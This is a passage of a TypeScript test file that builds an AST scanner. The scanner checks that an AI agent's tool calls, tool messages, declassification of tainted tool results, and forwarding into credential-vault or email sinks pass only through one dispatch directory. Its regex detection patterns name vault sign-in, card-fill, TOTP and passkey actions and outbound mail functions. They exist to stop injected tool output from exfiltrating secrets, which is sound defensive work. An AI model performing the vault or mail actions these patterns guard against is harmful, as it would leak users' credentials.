/**
 * RF-09/RF-10: Static AST single-dispatch boundary guard for `packages/hub/src/agent/`.
 *
 * Enforces that tool execution (`router.call`, Hub tool `.run`, MCP tool execution),
 * raw `{ role: "tool", ... }` message construction, direct forwarding into Vault
 * or AgentMail sinks, and unwrapping a `Tainted<T>` tool result (`declassify`) cannot
 * bypass the single authorized dispatch boundary.
 *
 * The only authorized boundary is `packages/hub/src/agent/dispatch/`. RF-10 removed the
 * pre-extraction `LEGACY_LOOP_ALLOWLIST`: `loop.ts` has no exemption, and neither has any
 * other file, so there is no way to pin a bypass in place.
 */
import { describe, expect, test } from "bun:test";
import { readdirSync, readFileSync } from "node:fs";
import { join, posix, relative, resolve, sep } from "node:path";
import ts from "typescript";

export const AGENT_ROOT_REL = "packages/hub/src/agent";
export const AUTHORIZED_DISPATCH_PREFIX = "packages/hub/src/agent/dispatch/";

export type DispatchViolationRule =
  | "router-call"
  | "hub-tool-run"
  | "mcp-tool-call"
  | "raw-tool-message"
  | "vault-or-mail-sink"
  | "tainted-declassify";

export interface SourceFileInput {
  /** Repo-relative POSIX path, e.g. `packages/hub/src/agent/loop.ts`. */
  path: string;
  content: string;
}

export interface DispatchViolation {
  file: string;
  line: number;
  column: number;
  enclosingFunction: string;
  rule: DispatchViolationRule;
  code: string;
  message: string;
}

export interface ScanResult {
  violations: DispatchViolation[];
}

/**
 * RF-10: the audited way back from a `Tainted<T>` tool result
 * (`packages/hub/src/agent/dispatch/tainted.ts`). Importing, re-exporting or calling it
 * outside the dispatch boundary is a bypass of the pipeline's sanitizer.
 */
const DECLASSIFY_NAMES = new Set(["declassify"]);

const TAINTED_MODULE_SPECIFIER = /(?:^|\/)tainted(?:\.[cm]?[jt]sx?)?$/;

const COLLECTION_READ_METHODS = new Set([
  "has",
  "includes",
  "filter",
  "map",
  "some",
  "every",
  "find",
  "findIndex",
  "forEach",
  "values",
  "keys",
  "entries",
  "slice",
  "join",
  "indexOf",
]);

const MCP_EXEC_METHODS = new Set([
  "call",
  "callTool",
  "execute",
  "invoke",
  "runTool",
]);

const DIRECT_SINK_METHODS =
  /^(sendEmail|send_email|sendAgentMail|send_agent_mail|sendPurelymail|send_purelymail|sendBotEmail|send_bot_email|vaultRun|vault_run|vaultSignIn|vault_sign_in|vaultFillCard|vault_fill_card|vaultFillTotp|vault_fill_totp|vaultPasskeyRegister|vault_passkey_register|vaultPasskeySignIn|vault_passkey_sign_in)$/i;

const DIRECT_SINK_IDENTIFIERS =
  /^(vault_|vault[A-Z]|agent_?mail|purelymail|bot_?email|send_?(?:email|purelymail|bot_?email)|sendEmail|sendAgentMail|sendPurelymail|sendBotEmail)/i;

const VAULT_OR_MAIL_RECEIVER = /vault|agent_?mail|purelymail|bot_?email/i;

const FENCING_HELPERS = new Set(["toolResultForModel", "fenceUntrusted"]);

const RAW_OUTPUT_PROPS = new Set([
  "output",
  "rawOutput",
  "toolOutput",
  "stdout",
  "stderr",
]);

const RAW_OUTPUT_IDENTIFIERS =
  /^(rawOutput|toolOutput|rawToolOutput|stdout|stderr)$/i;

const MESSAGE_ARRAY_MUTATORS = new Set(["push", "unshift", "splice", "concat"]);

const MESSAGE_ARRAY_RECEIVER = /messages?|msgs/i;

const ASSIGNMENT_OPERATORS = new Set<ts.SyntaxKind>([
  ts.SyntaxKind.EqualsToken,
  ts.SyntaxKind.PlusEqualsToken,
  ts.SyntaxKind.QuestionQuestionEqualsToken,
  ts.SyntaxKind.BarBarEqualsToken,
  ts.SyntaxKind.AmpersandAmpersandEqualsToken,
]);

type BindingOrigin =
  | { kind: "expr"; expr: ts.Expression; scope: Scope }
  | { kind: "prop"; receiver: BindingOrigin; prop: string; scope: Scope }
  | { kind: "opaque" };

interface BindingRecord {
  origins: BindingOrigin[];
  hasOpaqueOrigin: boolean;
}

interface ResolvedMemberAccess {
  receiver: BindingOrigin;
  member: string;
  scope: Scope;
}

class Scope {
  readonly parent: Scope | null;
  readonly bindings = new Map<string, BindingRecord>();

  constructor(parent: Scope | null) {
    this.parent = parent;
  }

  declare(name: string, origin: BindingOrigin | null): void {
    const existing = this.bindings.get(name);
    if (existing) {
      if (origin === null || origin.kind === "opaque") {
        existing.hasOpaqueOrigin = true;
      } else {
        existing.origins.push(origin);
      }
      return;
    }
    this.bindings.set(name, {
      origins: origin && origin.kind !== "opaque" ? [origin] : [],
      hasOpaqueOrigin: origin === null || origin.kind === "opaque",
    });
  }

  recordAssignment(name: string, origin: BindingOrigin): void {
    let cur: Scope | null = this;
    while (cur) {
      const rec = cur.bindings.get(name);
      if (rec) {
        if (origin.kind === "opaque") {
          rec.hasOpaqueOrigin = true;
        } else {
          rec.origins.push(origin);
        }
        return;
      }
      cur = cur.parent;
    }
    this.declare(name, origin);
  }

  lookup(name: string): { record: BindingRecord; owner: Scope } | null {
    let cur: Scope | null = this;
    while (cur) {
      const rec = cur.bindings.get(name);
      if (rec) return { record: rec, owner: cur };
      cur = cur.parent;
    }
    return null;
  }
}

function normalizePosix(filePath: string): string {
  return filePath.split(sep).join(posix.sep).replace(/^\.\//, "");
}

function unwrapExpression(expr: ts.Expression): ts.Expression {
  let current = expr;
  for (;;) {
    if (
      ts.isParenthesizedExpression(current) ||
      ts.isAsExpression(current) ||
      ts.isSatisfiesExpression(current) ||
      ts.isNonNullExpression(current) ||
      ts.isTypeAssertionExpression(current)
    ) {
      current = current.expression;
    } else {
      return current;
    }
  }
}

function unwrapAwaitAndParens(expr: ts.Expression): ts.Expression {
  let current = unwrapExpression(expr);
  while (ts.isAwaitExpression(current)) {
    current = unwrapExpression(current.expression);
  }
  return current;
}

function stringLiteralValue(expr: ts.Expression): string | null {
  const unwrapped = unwrapExpression(expr);
  if (
    ts.isStringLiteral(unwrapped) ||
    ts.isNoSubstitutionTemplateLiteral(unwrapped)
  ) {
    return unwrapped.text;
  }
  return null;
}

function propertyNameText(name: ts.PropertyName, scope?: Scope): string | null {
  if (
    ts.isIdentifier(name) ||
    ts.isStringLiteral(name) ||
    ts.isNoSubstitutionTemplateLiteral(name) ||
    ts.isNumericLiteral(name)
  ) {
    return name.text;
  }
  if (ts.isComputedPropertyName(name)) {
    if (scope) {
      const vals = resolveStringLiterals(name.expression, scope);
      return vals.length === 1 ? (vals[0] ?? null) : null;
    }
    return stringLiteralValue(name.expression);
  }
  return null;
}

function resolveStringLiterals(
  expr: ts.Expression,
  scope: Scope,
  visited = new Set<string>(),
): string[] {
  const unwrapped = unwrapExpression(expr);
  const exprKey = `str:${unwrapped.pos}:${unwrapped.end}@${scopeId(scope)}`;
  if (visited.has(exprKey)) return [];
  visited.add(exprKey);

  if (
    ts.isStringLiteral(unwrapped) ||
    ts.isNoSubstitutionTemplateLiteral(unwrapped)
  ) {
    return [unwrapped.text];
  }
  if (ts.isIdentifier(unwrapped)) {
    const key = `strId:${unwrapped.text}@${scopeId(scope)}`;
    if (visited.has(key)) return [];
    visited.add(key);
    const found = scope.lookup(unwrapped.text);
    if (!found) return [];
    const out = new Set<string>();
    for (const origin of found.record.origins) {
      for (const s of resolveOriginStringLiterals(origin, visited)) {
        out.add(s);
      }
    }
    return [...out];
  }
  if (
    ts.isBinaryExpression(unwrapped) &&
    unwrapped.operatorToken.kind === ts.SyntaxKind.PlusToken
  ) {
    const left = resolveStringLiterals(unwrapped.left, scope, visited);
    const right = resolveStringLiterals(unwrapped.right, scope, visited);
    const out: string[] = [];
    for (const l of left) {
      for (const r of right) {
        if (out.length < 16) out.push(l + r);
      }
    }
    return out;
  }
  const branches = expandBranchExpressions(unwrapped);
  if (branches) {
    const out = new Set<string>();
    for (const b of branches) {
      for (const s of resolveStringLiterals(b, scope, visited)) {
        out.add(s);
      }
    }
    return [...out];
  }
  return [];
}

function resolveOriginStringLiterals(
  origin: BindingOrigin,
  visited: Set<string>,
): string[] {
  if (origin.kind === "expr") {
    return resolveStringLiterals(origin.expr, origin.scope, visited);
  }
  if (origin.kind === "prop") {
    const propExprs = lookupObjectLiteralProperty(
      origin.receiver,
      origin.prop,
      new Set(visited),
    );
    const out = new Set<string>();
    for (const item of propExprs) {
      for (const s of resolveStringLiterals(item.expr, item.scope, visited)) {
        out.add(s);
      }
    }
    return [...out];
  }
  return [];
}

const scopeIds = new WeakMap<Scope, number>();
let nextScopeId = 1;
function scopeId(scope: Scope): number {
  let id = scopeIds.get(scope);
  if (id === undefined) {
    id = nextScopeId++;
    scopeIds.set(scope, id);
  }
  return id;
}

function isScopeBoundary(node: ts.Node): boolean {
  return (
    ts.isSourceFile(node) ||
    ts.isBlock(node) ||
    ts.isModuleBlock(node) ||
    ts.isCaseClause(node) ||
    ts.isDefaultClause(node) ||
    ts.isForStatement(node) ||
    ts.isForInStatement(node) ||
    ts.isForOfStatement(node) ||
    ts.isCatchClause(node) ||
    ts.isFunctionDeclaration(node) ||
    ts.isFunctionExpression(node) ||
    ts.isArrowFunction(node) ||
    ts.isMethodDeclaration(node) ||
    ts.isConstructorDeclaration(node) ||
    ts.isGetAccessorDeclaration(node) ||
    ts.isSetAccessorDeclaration(node)
  );
}

function bindBindingName(
  name: ts.BindingName,
  origin: BindingOrigin | null,
  scope: Scope,
): void {
  if (ts.isIdentifier(name)) {
    scope.declare(name.text, origin);
    return;
  }
  if (ts.isObjectBindingPattern(name)) {
    const baseOrigin: BindingOrigin = origin ?? { kind: "opaque" };
    for (const el of name.elements) {
      if (el.dotDotDotToken) {
        bindBindingName(el.name, { kind: "opaque" }, scope);
        continue;
      }
      const propName = el.propertyName
        ? propertyNameText(el.propertyName, scope)
        : ts.isIdentifier(el.name)
          ? el.name.text
          : null;
      if (propName !== null) {
        bindBindingName(
          el.name,
          { kind: "prop", receiver: baseOrigin, prop: propName, scope },
          scope,
        );
      } else {
        bindBindingName(el.name, { kind: "opaque" }, scope);
      }
    }
    return;
  }
  if (ts.isArrayBindingPattern(name)) {
    const arrayElems =
      origin?.kind === "expr" &&
      ts.isArrayLiteralExpression(unwrapExpression(origin.expr))
        ? (unwrapExpression(origin.expr) as ts.ArrayLiteralExpression).elements
        : null;
    name.elements.forEach((el, idx) => {
      if (ts.isOmittedExpression(el)) return;
      if (el.dotDotDotToken) {
        bindBindingName(el.name, { kind: "opaque" }, scope);
        return;
      }
      const elemExpr = arrayElems?.[idx];
      const elemOrigin: BindingOrigin =
        elemExpr && !ts.isSpreadElement(elemExpr) && origin?.kind === "expr"
          ? { kind: "expr", expr: elemExpr, scope: origin.scope }
          : { kind: "opaque" };
      bindBindingName(el.name, elemOrigin, scope);
    });
  }
}

function recordAssignmentTarget(
  lhs: ts.Expression,
  origin: BindingOrigin,
  scope: Scope,
): void {
  const unwrapped = unwrapExpression(lhs);
  if (ts.isIdentifier(unwrapped)) {
    scope.recordAssignment(unwrapped.text, origin);
    return;
  }
  if (
    ts.isBinaryExpression(unwrapped) &&
    unwrapped.operatorToken.kind === ts.SyntaxKind.EqualsToken
  ) {
    recordAssignmentTarget(unwrapped.left, origin, scope);
    recordAssignmentTarget(
      unwrapped.left,
      { kind: "expr", expr: unwrapped.right, scope },
      scope,
    );
    return;
  }
  if (ts.isObjectLiteralExpression(unwrapped)) {
    for (const prop of unwrapped.properties) {
      if (ts.isShorthandPropertyAssignment(prop)) {
        scope.recordAssignment(prop.name.text, {
          kind: "prop",
          receiver: origin,
          prop: prop.name.text,
          scope,
        });
        if (prop.objectAssignmentInitializer) {
          scope.recordAssignment(prop.name.text, {
            kind: "expr",
            expr: prop.objectAssignmentInitializer,
            scope,
          });
        }
      } else if (ts.isPropertyAssignment(prop)) {
        const propName = propertyNameText(prop.name, scope);
        recordAssignmentTarget(
          prop.initializer,
          propName !== null
            ? { kind: "prop", receiver: origin, prop: propName, scope }
            : { kind: "opaque" },
          scope,
        );
      } else if (ts.isSpreadAssignment(prop)) {
        recordAssignmentTarget(prop.expression, { kind: "opaque" }, scope);
      }
    }
    return;
  }
  if (ts.isArrayLiteralExpression(unwrapped)) {
    const arrayElems =
      origin.kind === "expr" &&
      ts.isArrayLiteralExpression(unwrapExpression(origin.expr))
        ? (unwrapExpression(origin.expr) as ts.ArrayLiteralExpression).elements
        : null;
    unwrapped.elements.forEach((el, idx) => {
      if (ts.isOmittedExpression(el)) return;
      if (ts.isSpreadElement(el)) {
        recordAssignmentTarget(el.expression, { kind: "opaque" }, scope);
        return;
      }
      const elemExpr = arrayElems?.[idx];
      const elemOrigin: BindingOrigin =
        elemExpr && !ts.isSpreadElement(elemExpr) && origin.kind === "expr"
          ? { kind: "expr", expr: elemExpr, scope: origin.scope }
          : { kind: "opaque" };
      recordAssignmentTarget(el, elemOrigin, scope);
    });
  }
}

function expandBranchExpressions(expr: ts.Expression): ts.Expression[] | null {
  if (ts.isConditionalExpression(expr)) {
    return [expr.whenTrue, expr.whenFalse];
  }
  if (ts.isBinaryExpression(expr)) {
    const op = expr.operatorToken.kind;
    if (
      op === ts.SyntaxKind.BarBarToken ||
      op === ts.SyntaxKind.QuestionQuestionToken ||
      op === ts.SyntaxKind.AmpersandAmpersandToken
    ) {
      return [expr.left, expr.right];
    }
    if (op === ts.SyntaxKind.CommaToken) {
      return [expr.right];
    }
  }
  return null;
}

function buildScopeTree(sf: ts.SourceFile): WeakMap<ts.Node, Scope> {
  const nodeScopes = new WeakMap<ts.Node, Scope>();
  const rootScope = new Scope(null);
  nodeScopes.set(sf, rootScope);

  const walk = (node: ts.Node, currentScope: Scope): void => {
    let scope = currentScope;
    if (node !== sf && isScopeBoundary(node)) {
      scope = new Scope(currentScope);
      nodeScopes.set(node, scope);
    }

    if (ts.isFunctionDeclaration(node) && node.name && node.body) {
      currentScope.declare(node.name.text, { kind: "opaque" });
    } else if (ts.isClassDeclaration(node) && node.name) {
      currentScope.declare(node.name.text, { kind: "opaque" });
    }

    if (
      ts.isFunctionDeclaration(node) ||
      ts.isFunctionExpression(node) ||
      ts.isArrowFunction(node) ||
      ts.isMethodDeclaration(node) ||
      ts.isConstructorDeclaration(node) ||
      ts.isSetAccessorDeclaration(node)
    ) {
      for (const param of node.parameters) {
        bindBindingName(param.name, { kind: "opaque" }, scope);
      }
    } else if (ts.isVariableDeclaration(node)) {
      const origin: BindingOrigin | null = node.initializer
        ? { kind: "expr", expr: node.initializer, scope }
        : null;
      bindBindingName(node.name, origin, scope);
    } else if (
      ts.isBinaryExpression(node) &&
      ASSIGNMENT_OPERATORS.has(node.operatorToken.kind)
    ) {
      recordAssignmentTarget(
        node.left,
        {
          kind: "expr",
          expr: node.right,
          scope,
        },
        scope,
      );
    }

    ts.forEachChild(node, (child) => walk(child, scope));
  };

  walk(sf, rootScope);
  return nodeScopes;
}

function getMemberAccess(
  callee: ts.Expression,
  scope?: Scope,
): { receiver: ts.Expression; member: string } | null {
  const unwrapped = unwrapExpression(callee);
  if (ts.isPropertyAccessExpression(unwrapped)) {
    return { receiver: unwrapped.expression, member: unwrapped.name.text };
  }
  if (ts.isElementAccessExpression(unwrapped)) {
    const member = scope
      ? (() => {
          const vals = resolveStringLiterals(
            unwrapped.argumentExpression,
            scope,
          );
          return vals.length === 1 ? (vals[0] ?? null) : null;
        })()
      : stringLiteralValue(unwrapped.argumentExpression);
    if (member !== null) {
      return { receiver: unwrapped.expression, member };
    }
  }
  return null;
}

function originKey(prefix: string, origin: BindingOrigin): string {
  if (origin.kind === "opaque") return `${prefix}:opaque`;
  if (origin.kind === "expr") {
    return `${prefix}:expr:${origin.expr.pos}:${origin.expr.end}@${scopeId(origin.scope)}`;
  }
  return `${prefix}:prop:${origin.prop}@${scopeId(origin.scope)}<${originKey("r", origin.receiver)}>`;
}

function lookupObjectLiteralProperty(
  origin: BindingOrigin,
  prop: string,
  visited = new Set<string>(),
): Array<{ expr: ts.Expression; scope: Scope }> {
  if (origin.kind === "opaque") return [];
  const key = `${originKey("obj", origin)}:${prop}`;
  if (visited.has(key)) return [];
  visited.add(key);

  if (origin.kind === "prop") {
    const parentExprs = lookupObjectLiteralProperty(
      origin.receiver,
      origin.prop,
      visited,
    );
    const out: Array<{ expr: ts.Expression; scope: Scope }> = [];
    for (const parent of parentExprs) {
      out.push(
        ...lookupObjectLiteralProperty(
          { kind: "expr", expr: parent.expr, scope: parent.scope },
          prop,
          visited,
        ),
      );
    }
    return out;
  }

  const unwrapped = unwrapAwaitAndParens(origin.expr);
  const branches = expandBranchExpressions(unwrapped);
  if (branches) {
    const out: Array<{ expr: ts.Expression; scope: Scope }> = [];
    for (const b of branches) {
      out.push(
        ...lookupObjectLiteralProperty(
          { kind: "expr", expr: b, scope: origin.scope },
          prop,
          visited,
        ),
      );
    }
    return out;
  }

  if (ts.isObjectLiteralExpression(unwrapped)) {
    const out: Array<{ expr: ts.Expression; scope: Scope }> = [];
    for (const p of unwrapped.properties) {
      if (ts.isPropertyAssignment(p)) {
        if (propertyNameText(p.name, origin.scope) === prop) {
          out.push({ expr: p.initializer, scope: origin.scope });
        }
      } else if (ts.isShorthandPropertyAssignment(p)) {
        if (p.name.text === prop) {
          out.push({ expr: p.name, scope: origin.scope });
        }
      } else if (ts.isSpreadAssignment(p)) {
        out.push(
          ...lookupObjectLiteralProperty(
            { kind: "expr", expr: p.expression, scope: origin.scope },
            prop,
            visited,
          ),
        );
      }
    }
    return out;
  }
  if (ts.isIdentifier(unwrapped)) {
    const found = origin.scope.lookup(unwrapped.text);
    if (!found) return [];
    const out: Array<{ expr: ts.Expression; scope: Scope }> = [];
    for (const sub of found.record.origins) {
      out.push(...lookupObjectLiteralProperty(sub, prop, visited));
    }
    return out;
  }
  return [];
}

function collectOriginTerminalNames(
  origin: BindingOrigin,
  visited = new Set<string>(),
): string[] {
  if (origin.kind === "opaque") return [];
  const key = originKey("term", origin);
  if (visited.has(key)) return [];
  visited.add(key);

  if (origin.kind === "prop") {
    const out = new Set<string>([origin.prop]);
    for (const propVal of lookupObjectLiteralProperty(
      origin.receiver,
      origin.prop,
    )) {
      for (const n of collectOriginTerminalNames(
        { kind: "expr", expr: propVal.expr, scope: propVal.scope },
        visited,
      )) {
        out.add(n);
      }
    }
    return [...out];
  }

  const unwrapped = unwrapAwaitAndParens(origin.expr);
  const branches = expandBranchExpressions(unwrapped);
  if (branches) {
    const out = new Set<string>();
    for (const b of branches) {
      for (const n of collectOriginTerminalNames(
        { kind: "expr", expr: b, scope: origin.scope },
        visited,
      )) {
        out.add(n);
      }
    }
    return [...out];
  }

  if (ts.isIdentifier(unwrapped)) {
    const out = new Set<string>([unwrapped.text]);
    const idKey = `termId:${unwrapped.text}@${scopeId(origin.scope)}`;
    if (!visited.has(idKey)) {
      visited.add(idKey);
      const found = origin.scope.lookup(unwrapped.text);
      if (found) {
        for (const sub of found.record.origins) {
          for (const n of collectOriginTerminalNames(sub, visited)) {
            out.add(n);
          }
        }
      }
    }
    return [...out];
  }
  const access = getMemberAccess(unwrapped, origin.scope);
  if (access) {
    const out = new Set<string>([access.member]);
    for (const propVal of lookupObjectLiteralProperty(
      { kind: "expr", expr: access.receiver, scope: origin.scope },
      access.member,
    )) {
      for (const n of collectOriginTerminalNames(
        { kind: "expr", expr: propVal.expr, scope: propVal.scope },
        visited,
      )) {
        out.add(n);
      }
    }
    return [...out];
  }
  if (ts.isCallExpression(unwrapped)) {
    return collectOriginTerminalNames(
      { kind: "expr", expr: unwrapped.expression, scope: origin.scope },
      visited,
    );
  }
  return [];
}

function collectOriginChainNames(
  origin: BindingOrigin,
  visited = new Set<string>(),
): string[] {
  if (origin.kind === "opaque") return [];
  const key = originKey("chain", origin);
  if (visited.has(key)) return [];
  visited.add(key);

  if (origin.kind === "prop") {
    const out = new Set<string>([origin.prop]);
    for (const n of collectOriginChainNames(origin.receiver, visited)) {
      out.add(n);
    }
    for (const propVal of lookupObjectLiteralProperty(
      origin.receiver,
      origin.prop,
    )) {
      for (const n of collectOriginChainNames(
        { kind: "expr", expr: propVal.expr, scope: propVal.scope },
        visited,
      )) {
        out.add(n);
      }
    }
    return [...out];
  }

  const out = new Set<string>();
  let current: ts.Expression | undefined = origin.expr;
  while (current) {
    const unwrapped = unwrapAwaitAndParens(current);
    const exprKey = `chainExpr:${unwrapped.pos}:${unwrapped.end}@${scopeId(origin.scope)}`;
    if (visited.has(exprKey)) break;
    visited.add(exprKey);

    const branches = expandBranchExpressions(unwrapped);
    if (branches) {
      for (const b of branches) {
        for (const n of collectOriginChainNames(
          { kind: "expr", expr: b, scope: origin.scope },
          visited,
        )) {
          out.add(n);
        }
      }
      break;
    }

    if (ts.isIdentifier(unwrapped)) {
      out.add(unwrapped.text);
      const idKey = `chainId:${unwrapped.text}@${scopeId(origin.scope)}`;
      if (!visited.has(idKey)) {
        visited.add(idKey);
        const found = origin.scope.lookup(unwrapped.text);
        if (found) {
          for (const sub of found.record.origins) {
            for (const n of collectOriginChainNames(sub, visited)) {
              out.add(n);
            }
          }
        }
      }
      break;
    }
    const access = getMemberAccess(unwrapped, origin.scope);
    if (access) {
      out.add(access.member);
      for (const propVal of lookupObjectLiteralProperty(
        { kind: "expr", expr: access.receiver, scope: origin.scope },
        access.member,
      )) {
        for (const n of collectOriginChainNames(
          { kind: "expr", expr: propVal.expr, scope: propVal.scope },
          visited,
        )) {
          out.add(n);
        }
      }
      current = access.receiver;
      continue;
    }
    if (ts.isCallExpression(unwrapped)) {
      for (const arg of unwrapped.arguments) {
        for (const lit of resolveStringLiterals(arg, origin.scope)) {
          out.add(lit);
        }
      }
      current = unwrapped.expression;
      continue;
    }
    break;
  }
  return [...out];
}

/**
 * Resolves a callee expression to all concrete or aliased member accesses it may
 * invoke (covering direct `a.b()`, `const r = a; r.b()`, `const { b } = a; b()`,
 * destructuring assignments, conditionals/logical expressions, `const fn = a.b; fn()`,
 * `a.b.bind(a)()`, `a.b.call(a, ...)` / `.apply(...)`, and `Reflect.apply(...)`).
 */
function resolveCallableTargets(
  expr: ts.Expression,
  scope: Scope,
  visited = new Set<string>(),
): {
  memberAccesses: ResolvedMemberAccess[];
  identifiers: string[];
} {
  const memberAccesses: ResolvedMemberAccess[] = [];
  const identifiers = new Set<string>();

  const inspectOrigin = (origin: BindingOrigin): void => {
    if (origin.kind === "opaque") return;
    const key = originKey("callOrig", origin);
    if (visited.has(key)) return;
    visited.add(key);
    if (origin.kind === "prop") {
      memberAccesses.push({
        receiver: origin.receiver,
        member: origin.prop,
        scope: origin.scope,
      });
      for (const propVal of lookupObjectLiteralProperty(
        origin.receiver,
        origin.prop,
      )) {
        inspectExpr(propVal.expr, propVal.scope);
      }
      return;
    }
    inspectExpr(origin.expr, origin.scope);
  };

  const inspectExpr = (e: ts.Expression, s: Scope): void => {
    const unwrapped = unwrapAwaitAndParens(e);
    const exprKey = `callExpr:${unwrapped.pos}:${unwrapped.end}@${scopeId(s)}`;
    if (visited.has(exprKey)) return;
    visited.add(exprKey);

    const branches = expandBranchExpressions(unwrapped);
    if (branches) {
      for (const b of branches) {
        inspectExpr(b, s);
      }
      return;
    }

    // Unwrap `.bind(...)` (e.g. `const fn = tool.run.bind(tool); fn()`)
    if (ts.isCallExpression(unwrapped)) {
      const bindAccess = getMemberAccess(unwrapped.expression, s);
      if (bindAccess && bindAccess.member === "bind") {
        inspectExpr(bindAccess.receiver, s);
        return;
      }
    }

    const access = getMemberAccess(unwrapped, s);
    if (access) {
      // Unwrap `target.call(thisArg, ...)` / `target.apply(thisArg, args)` when
      // `target` is itself a callable method or aliased method.
      if (access.member === "call" || access.member === "apply") {
        const inner = resolveCallableTargets(access.receiver, s, visited);
        if (inner.memberAccesses.length > 0) {
          memberAccesses.push(...inner.memberAccesses);
        }
        for (const id of inner.identifiers) identifiers.add(id);
      }

      memberAccesses.push({
        receiver: { kind: "expr", expr: access.receiver, scope: s },
        member: access.member,
        scope: s,
      });

      for (const propVal of lookupObjectLiteralProperty(
        { kind: "expr", expr: access.receiver, scope: s },
        access.member,
      )) {
        inspectExpr(propVal.expr, propVal.scope);
      }
      return;
    }

    if (ts.isIdentifier(unwrapped)) {
      identifiers.add(unwrapped.text);
      const key = `callId:${unwrapped.text}@${scopeId(s)}`;
      if (visited.has(key)) return;
      visited.add(key);
      const found = s.lookup(unwrapped.text);
      if (found) {
        for (const origin of found.record.origins) {
          inspectOrigin(origin);
        }
      }
    }
  };

  inspectExpr(expr, scope);
  return { memberAccesses, identifiers: [...identifiers] };
}

/**
 * Detects locally fabricated DB-like receivers (object literals with properties,
 * method declarations, getters, or spreads; local class instances; or calls to
 * locally declared factory functions) so they can NEVER claim SQLite exemption.
 */
function isLocallyFabricatedDbReceiver(
  origin: BindingOrigin,
  visited = new Set<string>(),
): boolean {
  if (origin.kind === "opaque") return false;
  const key = originKey("fabDb", origin);
  if (visited.has(key)) return false;
  visited.add(key);

  if (origin.kind === "prop") {
    if (isLocallyFabricatedDbReceiver(origin.receiver, visited)) return true;
    for (const propVal of lookupObjectLiteralProperty(
      origin.receiver,
      origin.prop,
    )) {
      if (
        isLocallyFabricatedDbReceiver(
          { kind: "expr", expr: propVal.expr, scope: propVal.scope },
          visited,
        )
      ) {
        return true;
      }
    }
    return false;
  }

  const unwrapped = unwrapAwaitAndParens(origin.expr);
  if (ts.isObjectLiteralExpression(unwrapped)) {
    return true;
  }
  const branches = expandBranchExpressions(unwrapped);
  if (branches) {
    return branches.some((b) =>
      isLocallyFabricatedDbReceiver(
        { kind: "expr", expr: b, scope: origin.scope },
        visited,
      ),
    );
  }
  if (ts.isNewExpression(unwrapped)) {
    const ctor = unwrapExpression(unwrapped.expression);
    if (ts.isIdentifier(ctor) && origin.scope.lookup(ctor.text) !== null) {
      return true;
    }
    return false;
  }
  if (ts.isCallExpression(unwrapped)) {
    const callee = unwrapExpression(unwrapped.expression);
    if (ts.isIdentifier(callee) && origin.scope.lookup(callee.text) !== null) {
      return true;
    }
    return false;
  }
  if (ts.isIdentifier(unwrapped)) {
    const idKey = `fabDbId:${unwrapped.text}@${scopeId(origin.scope)}`;
    if (visited.has(idKey)) return false;
    visited.add(idKey);
    const found = origin.scope.lookup(unwrapped.text);
    if (!found) return false;
    return found.record.origins.some((sub) =>
      isLocallyFabricatedDbReceiver(sub, visited),
    );
  }
  return false;
}

/**
 * Establishes by provenance (NEVER by variable name) whether a `.run(...)`
 * receiver is a SQLite prepared statement (`*.prepare(...)` or `*.query(...)`,
 * directly or via local variables whose every assignment resolves to one).
 */
function isProvenSqliteStatement(
  origin: BindingOrigin,
  visited = new Set<string>(),
): boolean {
  if (origin.kind === "opaque") return false;
  const key = originKey("sql", origin);
  if (visited.has(key)) return false;
  visited.add(key);

  if (origin.kind === "prop") {
    const propVals = lookupObjectLiteralProperty(origin.receiver, origin.prop);
    return (
      propVals.length > 0 &&
      propVals.every((v) =>
        isProvenSqliteStatement(
          { kind: "expr", expr: v.expr, scope: v.scope },
          new Set(visited),
        ),
      )
    );
  }

  const unwrapped = unwrapAwaitAndParens(origin.expr);
  const branches = expandBranchExpressions(unwrapped);
  if (branches) {
    return branches.every((b) =>
      isProvenSqliteStatement(
        { kind: "expr", expr: b, scope: origin.scope },
        new Set(visited),
      ),
    );
  }

  if (ts.isCallExpression(unwrapped)) {
    const inner = getMemberAccess(unwrapped.expression, origin.scope);
    if (
      inner &&
      (inner.member === "prepare" || inner.member === "query") &&
      unwrapped.arguments.length >= 1
    ) {
      // Do not trust `.query(...)` / `.prepare(...)` on a known dispatch/sink receiver
      // or any locally fabricated object/method/class/factory receiver.
      const recvOrigin: BindingOrigin = {
        kind: "expr",
        expr: inner.receiver,
        scope: origin.scope,
      };
      if (isLocallyFabricatedDbReceiver(recvOrigin)) {
        return false;
      }
      const recvChain = collectOriginChainNames(recvOrigin);
      const isForbiddenRecv = recvChain.some(
        (name) =>
          /^(tool|router|mcp)$/i.test(name) ||
          VAULT_OR_MAIL_RECEIVER.test(name),
      );
      return !isForbiddenRecv;
    }
    return false;
  }

  if (ts.isIdentifier(unwrapped)) {
    const idKey = `sqlId:${unwrapped.text}@${scopeId(origin.scope)}`;
    if (visited.has(idKey)) return false;
    visited.add(idKey);
    const found = origin.scope.lookup(unwrapped.text);
    if (
      !found ||
      found.record.hasOpaqueOrigin ||
      found.record.origins.length === 0
    ) {
      return false;
    }
    return found.record.origins.every((sub) =>
      isProvenSqliteStatement(sub, new Set(visited)),
    );
  }

  const access = getMemberAccess(unwrapped, origin.scope);
  if (access) {
    const propVals = lookupObjectLiteralProperty(
      { kind: "expr", expr: access.receiver, scope: origin.scope },
      access.member,
    );
    return (
      propVals.length > 0 &&
      propVals.every((v) =>
        isProvenSqliteStatement(
          { kind: "expr", expr: v.expr, scope: v.scope },
          new Set(visited),
        ),
      )
    );
  }

  return false;
}

interface TrustedFencingBindings {
  directNames: Set<string>;
  namespaceNames: Set<string>;
  isCanonicalUntrustedFile: boolean;
}

const CANONICAL_UNTRUSTED_PATHS = new Set([
  "packages/hub/src/agent/untrusted.ts",
  "packages/hub/src/agent/untrusted",
  "packages/hub/src/agent/untrusted.js",
]);

/**
 * Only trusts `fenceUntrusted` / `toolResultForModel` when imported directly
 * from `packages/hub/src/agent/untrusted.ts` (never opaque parameter methods
 * like `helpers.fenceUntrusted(...)`, local shadows, or arbitrary modules).
 */
function collectTrustedFencingBindings(
  sf: ts.SourceFile,
  normPath: string,
): TrustedFencingBindings {
  const directNames = new Set<string>();
  const namespaceNames = new Set<string>();
  const isCanonicalUntrustedFile =
    normPath === "packages/hub/src/agent/untrusted.ts";

  if (isCanonicalUntrustedFile) {
    for (const helper of FENCING_HELPERS) directNames.add(helper);
  }

  for (const stmt of sf.statements) {
    if (!ts.isImportDeclaration(stmt)) continue;
    if (!ts.isStringLiteral(stmt.moduleSpecifier)) continue;
    const spec = stmt.moduleSpecifier.text;
    if (!spec.startsWith(".")) continue;
    const resolved = posix.normalize(posix.join(posix.dirname(normPath), spec));
